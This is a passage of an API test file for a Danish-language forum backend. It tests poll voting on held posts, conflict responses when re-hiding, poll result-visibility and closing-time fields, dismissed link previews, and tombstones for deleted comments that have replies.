 * `isHidden: false` and the polls it builds get the truth. That assumption was
 * the reason the detail read and the moderation queue both had to patch `can`
 * after the fact — and why neither of them patched the polls.
 */
describe("can.vote on a held post's poll", () => {
  let heldWithPoll: number;
  let pollId: number;
  const DIGEST = "b".repeat(40);

  beforeAll(async () => {
    heldWithPoll = await seedPost(author.id, "Med afstemning");
    const [poll] = await admin<{ id: number }[]>`
      INSERT INTO polls (post_id, name, type, status, results, chart_type, voters_visible)
      VALUES (${heldWithPoll}, 'poll', 'regular', 'open', 'always', 'bar', true)
      RETURNING id`;
    pollId = Number(poll!.id);
    await admin`INSERT INTO poll_options (poll_id, digest, html)
                VALUES (${pollId}, ${DIGEST}, 'Ja')`;
  });

  it("is true while the post is visible, and the vote lands", async () => {
    const res = await get(`/api/v1/posts/${heldWithPoll}`, member);
    expect(res.statusCode).toBe(200);
    expect(res.json().data.polls[0].can.vote).toBe(true);
    expect(
      (await send("PUT", `/api/v1/posts/${heldWithPoll}/polls/${pollId}/vote`, member, {
        optionDigests: [DIGEST],
      })).statusCode,
    ).toBe(200);
  });

  it("goes false the moment the post is held, for both principals who can still read it", async () => {
    await admin`UPDATE posts SET hidden_at = now() WHERE id = ${heldWithPoll}`;
    for (const user of [author, moderator]) {
      const res = await get(`/api/v1/posts/${heldWithPoll}`, user);
      expect(res.statusCode).toBe(200);
      expect(res.json().data.isHidden).toBe(true);
      // Beside `can.react`, which has said false since the round before.
      expect(res.json().data.can.react).toBe(false);
      expect(res.json().data.polls[0].can.vote).toBe(false);
      expect(
        (await send("PUT", `/api/v1/posts/${heldWithPoll}/polls/${pollId}/vote`, user, {
          optionDigests: [DIGEST],
        })).statusCode,
      ).toBe(404);
      expect(
        (await send("DELETE", `/api/v1/posts/${heldWithPoll}/polls/${pollId}/vote`, user))
          .statusCode,
      ).toBe(404);
    }
  });

  it("says the same thing on the moderation queue's embedded card", async () => {
    await admin`INSERT INTO moderation_flags
                  (post_id, group_id, flagged_by_id, is_automatic, status, reason)
                VALUES (${heldWithPoll}, ${publicG.id}, NULL, true, 'pending', 'afventer')`;
    const queue = await get(`/api/v1/groups/${publicG.id}/flags`, moderator);
    expect(queue.statusCode).toBe(200);
    const row = queue
      .json<{ data: { content: { state: string; post?: { id: number; isHidden: boolean; polls: { can: { vote: boolean } }[] } } }[] }>()
      .data.find((f) => f.content?.state === "post" && f.content.post?.id === heldWithPoll);
    expect(row).toBeDefined();
    expect(row!.content.post!.isHidden).toBe(true);
    expect(row!.content.post!.polls[0]!.can.vote).toBe(false);
  });
});

/**
 * `can.hide` SAID FALSE AND THE ROUTE SAID 200 — D11's OTHER DIRECTION
 *
 * `postCapabilities.hide` is `canModerate && !post.isHidden` and has always
 * carried the comment "Already hidden posts have nothing to hide";
 * `commentCapabilities.hide` says the same, and two tests in this file and two
 * in `api-v1-moderation.test.ts` assert the `false`. The route enforced only
 * the `canModerate` half, so a moderator was told `can.hide: false` on a held
 * post and got a 200 when they did it anyway.
 *
 * D11 binds `can` to the enforced predicate in BOTH directions — a `false` the
 * route honours anyway is the same defect as a `true` it refuses, and it is
 * the direction `postCapabilities.comment`'s own note cites as the reason that
 * arm does NOT take the hold. `409 conflict` on the precedent one capability
 * over: a second report of the same post is a 409 and `can.flag` goes false
 * once it has been used.
 */
describe("POST /api/v1/posts/{id}/hide on a post that is already hidden", () => {
  it("is a 409, which is what can.hide has been saying", async () => {
    const id = await seedPost(author.id);
    const first = await send("POST", `/api/v1/posts/${id}/hide`, moderator, {
      reason: "spam",
    });
    expect(first.statusCode).toBe(200);
    expect(first.json().data.can.hide).toBe(false);

    const again = await send("POST", `/api/v1/posts/${id}/hide`, moderator, {
      reason: "spam igen",
    });
    expect(again.statusCode).toBe(409);
    expect(again.json().error.code).toBe("conflict");

    // The row is untouched: no second audit line, no rewritten reason.
    const [row] = await admin<{ hidden_reason: string }[]>`
      SELECT hidden_reason FROM posts WHERE id = ${id}`;
    expect(row!.hidden_reason).toBe("spam");
  });

  it("is a 409 the same way on a post that is not hidden, for unhide", async () => {
    const id = await seedPost(author.id);
    const res = await send("POST", `/api/v1/posts/${id}/unhide`, moderator, {});
    expect(res.statusCode).toBe(409);
  });

  it("still hides a COMMENT, and refuses the second one", async () => {
    const root = await seedPost(author.id, "Rod til skjul");
    const cmt = await createPost({
      groupId: publicG.id,
      authorId: member.id,
      bodyRaw: "Grov kommentar",
      parentId: root,
    });
    expect(
      (await send("POST", `/api/v1/posts/${cmt}/hide`, moderator, { reason: "grov" }))
        .statusCode,
    ).toBe(200);
    expect(
      (await send("POST", `/api/v1/posts/${cmt}/hide`, moderator, { reason: "grov" }))
        .statusCode,
    ).toBe(409);
    // And unhide, once, still works.
    expect(
      (await send("POST", `/api/v1/posts/${cmt}/unhide`, moderator, {})).statusCode,
    ).toBe(200);
  });
});

/**
 * `results` AND `closeAt` ARE WRITABLE — OSO-548. Why the two fields are one
 * feature, and why a read-side rule with no write side was not one, is
 * theta-internal/port/API-V1-BUILD-LOG.md O-30; these tests are why they cannot be split.
 */
describe("PATCH /api/v1/posts/{id} — who may see the result, and when it closes", () => {
  const pollSettings = (id: number) =>
    admin<{ results: string; close_at: Date | null }[]>`
      SELECT results, close_at FROM polls WHERE post_id = ${id}`;

  /** Far enough out that no clock skew on a slow CI box reaches it. */
  const future = () => new Date(Date.now() + 86_400_000).toISOString();

  it("stores the chosen `results` on the row", async () => {
    const id = await seedPost(author.id, "Kun for stab");
    const res = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [
        { name: "Hvem ser?", results: "staff_only", options: ["Ja", "Nej"] },
      ],
    });
    expect(res.statusCode).toBe(200);
    expect(res.json().data.polls[0].results).toBe("staff_only");
    expect((await pollSettings(id))[0]!.results).toBe("staff_only");
  });

  /**
   * THE DEFAULT IS STILL THE DEFAULT. Every poll written before this field
   * existed is `always`, and one written without it has to mean the same
   * thing — otherwise the composer's untouched advanced section would quietly
   * change what an ordinary poll does.
   */
  it("leaves a poll that does not mention `results` on `always`", async () => {
    const id = await seedPost(author.id, "Uden indstilling");
    const res = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [{ name: "Hvornår?", options: ["Fredag", "Lørdag"] }],
    });
    expect(res.statusCode).toBe(200);
    expect(res.json().data.polls[0].results).toBe("always");
    expect((await pollSettings(id))[0]!.close_at).toBeNull();
  });

  it("stores a closing time and reports it on the wire", async () => {
    const id = await seedPost(author.id, "Lukker snart");
    const closeAt = future();
    const res = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [{ name: "Hvornår?", closeAt, options: ["Ja", "Nej"] }],
    });
    expect(res.statusCode).toBe(200);
    expect(new Date(res.json().data.polls[0].closeAt).toISOString()).toBe(closeAt);
    expect((await pollSettings(id))[0]!.close_at).not.toBeNull();
    // Still OPEN — the closing time is in the future, and `status` is derived.
    expect(res.json().data.polls[0].status).toBe("open");
  });

  /**
   * THE COMBINATION THAT WOULD HIDE A RESULT FOREVER. Refused with the field
   * named, rather than accepted into a row nobody can ever read the tally of.
   */
  it("refuses `on_close` with no closing time, naming the field", async () => {
    const id = await seedPost(author.id, "Umuligt");
    const res = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [{ name: "Aldrig?", results: "on_close", options: ["Ja", "Nej"] }],
    });
    expect(res.statusCode).toBe(422);
    expect(res.json().error.fields[0].path).toBe("polls.0.closeAt");
    // Nothing persisted — the refusal is not a partial write.
    expect(await pollSettings(id)).toEqual([]);
  });

  it("refuses a closing time that has already passed, on any `results`", async () => {
    const id = await seedPost(author.id, "For sent");
    const past = new Date(Date.now() - 60_000).toISOString();
    for (const results of ["always", "on_close"]) {
      const res = await send("PATCH", `/api/v1/posts/${id}`, author, {
        polls: [{ name: "Lukket ved fødslen", results, closeAt: past, options: ["Ja", "Nej"] }],
      });
      expect(res.statusCode).toBe(422);
      expect(res.json().error.fields[0].path).toBe("polls.0.closeAt");
    }
  });

  /**
   * `PATCH {polls}` IS A REPLACEMENT, NOT AN ECHO. A client that sends the
   * existing poll back after its closing time passed is asking to create a
   * poll that is already closed, and gets the same 422 a new one would (the
   * votes it carried would be a 409 first). Editing the text is a PATCH
   * without `polls` — pinned here so the app client is not surprised by it.
   */
  it("refuses a poll re-sent unchanged after it closed; an edit leaves `polls` out", async () => {
    const id = await seedPost(author.id, "Ekko");
    const polls = [{ name: "Hvornår?", closeAt: future(), options: ["Ja", "Nej"] }];
    expect((await send("PATCH", `/api/v1/posts/${id}`, author, { polls })).statusCode).toBe(200);
    await admin`UPDATE polls SET close_at = now() - interval '1 minute' WHERE post_id = ${id}`;
    const closed = (await pollSettings(id))[0]!.close_at!.toISOString();

    const echoed = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [{ ...polls[0], closeAt: closed }],
    });
    expect(echoed.statusCode).toBe(422);
    expect(echoed.json().error.fields[0].path).toBe("polls.0.closeAt");

    const edited = await send("PATCH", `/api/v1/posts/${id}`, author, {
      bodyMarkdown: "Rettet tekst",
    });
    expect(edited.statusCode).toBe(200);
    expect(edited.json().data.polls[0].status).toBe("closed");
  });

  /** `null` is the same statement as absent: a poll that stays open. */
  it("takes an explicit null closing time", async () => {
    const id = await seedPost(author.id, "Bliver åben");
    const res = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [{ name: "Hvornår?", closeAt: null, options: ["Ja", "Nej"] }],
    });
    expect(res.statusCode).toBe(200);
    expect(res.json().data.polls[0].closeAt).toBeNull();
  });

  it("refuses a `results` value the read side would have to fail closed on", async () => {
    const id = await seedPost(author.id, "Ukendt");
    const res = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [{ name: "Hvad?", results: "sometimes", options: ["Ja", "Nej"] }],
    });
    expect(res.statusCode).toBe(422);
  });

  /**
   * ────────────────────────────────────────────────────────────────────────
   * THE WHOLE POINT, END TO END: set through the contract, honoured on read.
   * ────────────────────────────────────────────────────────────────────────
   * Before OSO-548 this test could not be written — there was no way to make
   * a poll that was not `always`.
   */
  it("withholds the counts of a poll CREATED through the contract as `on_vote`", async () => {
    const id = await seedPost(author.id, "Stem for at se");
    const created = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [{ name: "Ser du tal?", results: "on_vote", options: ["Ja", "Nej"] }],
    });
    expect(created.statusCode).toBe(200);

    // The author has not voted, so the author may not see it either.
    const poll = created.json().data.polls[0];
    expect(poll.voterCount).toBeNull();
    expect(poll.options.map((o: { voteCount: unknown }) => o.voteCount)).toEqual([
      null,
      null,
    ]);
  });

  /**
   * A `status` DERIVED FROM `close_at`, so the client is never on the other
   * side of the question from the server. `PollDisplay` reads `status` alone
   * to decide whether to draw an open ballot; the raw column would have said
   * "open" here while the vote endpoint refused the vote.
   */
  it("reports a poll whose closing time has passed as closed", async () => {
    const id = await seedPost(author.id, "Udløbet");
    const created = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [{ name: "Hvornår?", closeAt: future(), options: ["Ja", "Nej"] }],
    });
    expect(created.json().data.polls[0].status).toBe("open");

    await admin`UPDATE polls SET close_at = now() - interval '1 minute' WHERE post_id = ${id}`;
    const read = await get(`/api/v1/posts/${id}`, author);
    expect(read.json().data.polls[0].status).toBe("closed");
    expect(read.json().data.polls[0].can.vote).toBe(false);
  });
});

/**
 * A CLOSED LINK-PREVIEW CARD STAYS CLOSED — OSO-568
 *
 * The composer draws a card for the first link in the text and offers a
 * dismiss button; the card under a PUBLISHED post is derived from the body at
 * read time. Nothing carried the author's answer between the two, so the card
 * came back the moment the post was saved. Reported against a post; a comment
 * draws the same card from the same component and had the same defect, which
 * is why the comment path is pinned here rather than only the post's.
 *
 * THE URL RATHER THAN A FLAG is what the last two cases are about: the editors
 * carry no preview UI at all, so a sticky boolean would have no way back on.
 * An omitted field leaves the dismissal alone, and a dismissal that no longer
 * names the post's link simply stops applying — which is the read side's job,
 * not this route's.
 */
describe("POST /api/v1/posts/{id}/comments — the dismissed link preview (OSO-568)", () => {
  const LINK = "https://example.org/artikel?a=1&b=2";

  it("stores what the commenter dismissed and serves it back on the thread", async () => {
    const id = await seedPost(author.id, "Rod");
    const res = await send("POST", `/api/v1/posts/${id}/comments`, member, {
      bodyMarkdown: `Se her ${LINK}`,
      dismissedLinkPreviewUrl: LINK,
    });
    expect(res.statusCode).toBe(201);
    expect(res.json().data.dismissedLinkPreviewUrl).toBe(LINK);

    const thread = await get(`/api/v1/posts/${id}/comments`, member);
    expect(thread.json().data[0].dismissedLinkPreviewUrl).toBe(LINK);
  });

  it("is null when the commenter left the card alone", async () => {
    const id = await seedPost(author.id, "Rod");
    const res = await send("POST", `/api/v1/posts/${id}/comments`, member, {
      bodyMarkdown: `Se her ${LINK}`,
    });
    expect(res.statusCode).toBe(201);
    expect(res.json().data.dismissedLinkPreviewUrl).toBeNull();
  });
});

describe("PATCH /api/v1/posts/{id} — the dismissed link preview (OSO-568)", () => {
  const FIRST = "https://example.org/foerste";
  const SECOND = "https://example.org/anden";

  /** A post that already carries a dismissal, written the way the composer does. */
  async function seedDismissed() {
    const id = await seedPost(author.id, "Rod");
    const comment = await send("POST", `/api/v1/posts/${id}/comments`, author, {
      bodyMarkdown: `Se her ${FIRST}`,
      dismissedLinkPreviewUrl: FIRST,
    });
    return comment.json().data.id as number;
  }

  it("leaves it alone when the edit does not name it (§1.7)", async () => {
    const commentId = await seedDismissed();
    const res = await send("PATCH", `/api/v1/posts/${commentId}`, author, {
      bodyMarkdown: `Rettet, men stadig ${FIRST}`,
    });
    expect(res.statusCode).toBe(200);
    expect(res.json().data.dismissedLinkPreviewUrl).toBe(FIRST);
  });

  it("keeps naming the OLD link when the edit points somewhere else", async () => {
    const commentId = await seedDismissed();
    const res = await send("PATCH", `/api/v1/posts/${commentId}`, author, {
      bodyMarkdown: `Nu i stedet ${SECOND}`,
    });
    expect(res.statusCode).toBe(200);
    // Still the url that was dismissed — NOT a flag that would go on
    // suppressing whatever the post points at next. The new link no longer
    // matches it, so the reader gets a card for it.
    expect(res.json().data.dismissedLinkPreviewUrl).toBe(FIRST);
    expect(res.json().data.bodyHtml).toContain(SECOND);
  });

  it("clears it when the edit sends null", async () => {
    const commentId = await seedDismissed();
    const res = await send("PATCH", `/api/v1/posts/${commentId}`, author, {
      dismissedLinkPreviewUrl: null,
    });
    expect(res.statusCode).toBe(200);
    expect(res.json().data.dismissedLinkPreviewUrl).toBeNull();
  });
});

/**
 * OSO-583 — A DELETED COMMENT THAT HAS REPLIES KEEPS ITS PLACE.
 *
 * The thread's recursive walk used to filter `deleted_at IS NULL` in both
 * arms, so deleting one comment silently took every answer to it out of the
 * thread. It leaves a TOMBSTONE now: the row, its id, its depth and its reply
 * count, and nothing else — no author, no body, no attachments, no reactions
 * and no affordances.
 *
 * Three properties, and the second is the one a plausible implementation gets
 * wrong: a deleted LEAF still vanishes (a tombstone over nothing is litter),
 * and "has replies" is TRANSITIVE (a chain of two deletions above a survivor
 * must keep every link, or the survivor is orphaned in the client's tree).
 */
describe("GET /api/v1/posts/{id}/comments — a deleted comment with replies (OSO-583)", () => {
  let root: number;
  let parent: number;
  let reply: number;
  let leaf: number;
  /** top → mid → alive: two deletions stacked above one survivor. */
  let chainTop: number;
  let chainMid: number;
  let chainAlive: number;

  beforeAll(async () => {
    root = await createPost({
      groupId: publicG.id,
      authorId: author.id,
      bodyRaw: "Traad med sletninger",
    });
    const comment = async (parentId: number, body: string, who = member) =>
      createPost({
        groupId: publicG.id,
        authorId: who.id,
        bodyRaw: body,
        parentId,
      });

    parent = await comment(root, "Bliver slettet");
    reply = await comment(parent, "Svar der overlever", author);
    leaf = await comment(root, "Slettet uden svar");

    chainTop = await comment(root, "Kaede: top");
    chainMid = await comment(chainTop, "Kaede: midt");
    chainAlive = await comment(chainMid, "Kaede: i live", author);

    await admin`UPDATE posts SET deleted_at = now()
                 WHERE id IN (${parent}, ${leaf}, ${chainTop}, ${chainMid})`;
  });

  afterAll(async () => {
    await admin`DELETE FROM posts WHERE id IN (
      ${chainAlive}, ${chainMid}, ${chainTop}, ${leaf}, ${reply}, ${parent}, ${root})`;
  });

  async function thread(user: SeededUser) {
    const res = await get(`/api/v1/posts/${root}/comments?limit=100`, user);
    expect(res.statusCode).toBe(200);
    return res.json<{
      data: {
        id: number;
        state: string;
        depth: number;
        parentId: number | null;
        replyCount: number;
        author: unknown;
        bodyHtml: string;
        can: Record<string, boolean>;
        attachments: unknown[];
        reactions: { counts: unknown[]; mine: string | null };
      }[];
    }>().data;
  }

  it("keeps the row, in place, and drops the deleted leaf entirely", async () => {
    const rows = await thread(member);
    expect(rows.map((c) => c.id)).toEqual([
      parent,
      reply,
      chainTop,
      chainMid,
      chainAlive,
    ]);
    // The leaf had nothing under it, so there is no shape to hold open.
    expect(rows.map((c) => c.id)).not.toContain(leaf);
    // Depth-first order and the nesting are exactly what they were before the
    // delete — which is the whole point.
    expect(rows.map((c) => c.depth)).toEqual([0, 1, 0, 1, 2]);
    expect(rows.find((c) => c.id === reply)!.parentId).toBe(parent);
    expect(rows.find((c) => c.id === chainAlive)!.parentId).toBe(chainMid);
  });

  it("ships the removed shape and nothing else", async () => {
    const rows = await thread(member);
    const stone = rows.find((c) => c.id === parent)!;

    expect(stone.state).toBe("removed");
    expect(stone.author).toBeNull();
    expect(stone.bodyHtml).toBe("");
    expect(stone.attachments).toEqual([]);
    expect(stone.reactions).toEqual({ counts: [], mine: null });
    // Every affordance, including the author's own and a moderator's: there
    // is nothing left to edit, hide, report or reply to.
    expect(Object.values(stone.can).every((v) => v === false)).toBe(true);

    // …and a live row beside it is untouched.
    expect(rows.find((c) => c.id === reply)!.state).toBe("comment");
  });

  it("is a tombstone for its own author and for a moderator too", async () => {
    for (const who of [member, moderator, author]) {
      const stone = (await thread(who)).find((c) => c.id === parent)!;
      expect(stone.state).toBe("removed");
      expect(stone.can.delete).toBe(false);
    }
  });

  it("counts the tombstone in its parent's replyCount", async () => {
    const rows = await thread(member);
    // `chainTop` renders one child — `chainMid`, itself a tombstone. Counting
    // undeleted children alone would say 0 over a visible row.
    expect(rows.find((c) => c.id === chainTop)!.replyCount).toBe(1);
    expect(rows.find((c) => c.id === chainMid)!.replyCount).toBe(1);
    expect(rows.find((c) => c.id === parent)!.replyCount).toBe(1);
    expect(rows.find((c) => c.id === reply)!.replyCount).toBe(0);
  });

  it("keeps the tombstone at ?depth=1, which walks the subtree to answer", async () => {
    const res = await get(`/api/v1/posts/${root}/comments?depth=1`, member);
    // The direct replies: the tombstone and the chain's top, both deleted and
    // both kept. `depth=1` used to skip the recursive arm entirely, which
    // cannot see whether a deleted direct reply has anything under it.
    expect(res.json().data.map((c: { id: number }) => c.id)).toEqual([parent, chainTop]);
  });

  it("moves the ?ifChanged= token when a comment is deleted", async () => {
    const before = (await get(`/api/v1/posts/${root}/comments`, member)).json().meta
      .state as string;
    const extra = await createPost({
      groupId: publicG.id,
      authorId: member.id,
      bodyRaw: "Endnu et svar",
      parentId: parent,
    });
    const withExtra = (await get(`/api/v1/posts/${root}/comments`, member)).json().meta
      .state as string;
    expect(withExtra).not.toBe(before);

    // The delete is what has to move it: the row STAYS in the document now, so
    // nothing about the walk's size changes — `deletedCount`/`maxDeleted` are
    // the marks that see it, and they were already there.
    await admin`UPDATE posts SET deleted_at = now() WHERE id = ${extra}`;
    const afterDelete = (await get(`/api/v1/posts/${root}/comments`, member)).json().meta
      .state as string;
    expect(afterDelete).not.toBe(withExtra);

    await admin`DELETE FROM posts WHERE id = ${extra}`;
  });

  it("stops tombstoning once the last surviving reply is gone", async () => {
    await admin`UPDATE posts SET deleted_at = now() WHERE id = ${reply}`;
    const rows = await thread(member);
    // `parent` and `reply` are both deleted with nothing alive under them.
    expect(rows.map((c) => c.id)).not.toContain(parent);
    expect(rows.map((c) => c.id)).not.toContain(reply);
    await admin`UPDATE posts SET deleted_at = NULL WHERE id = ${reply}`;
  });
});
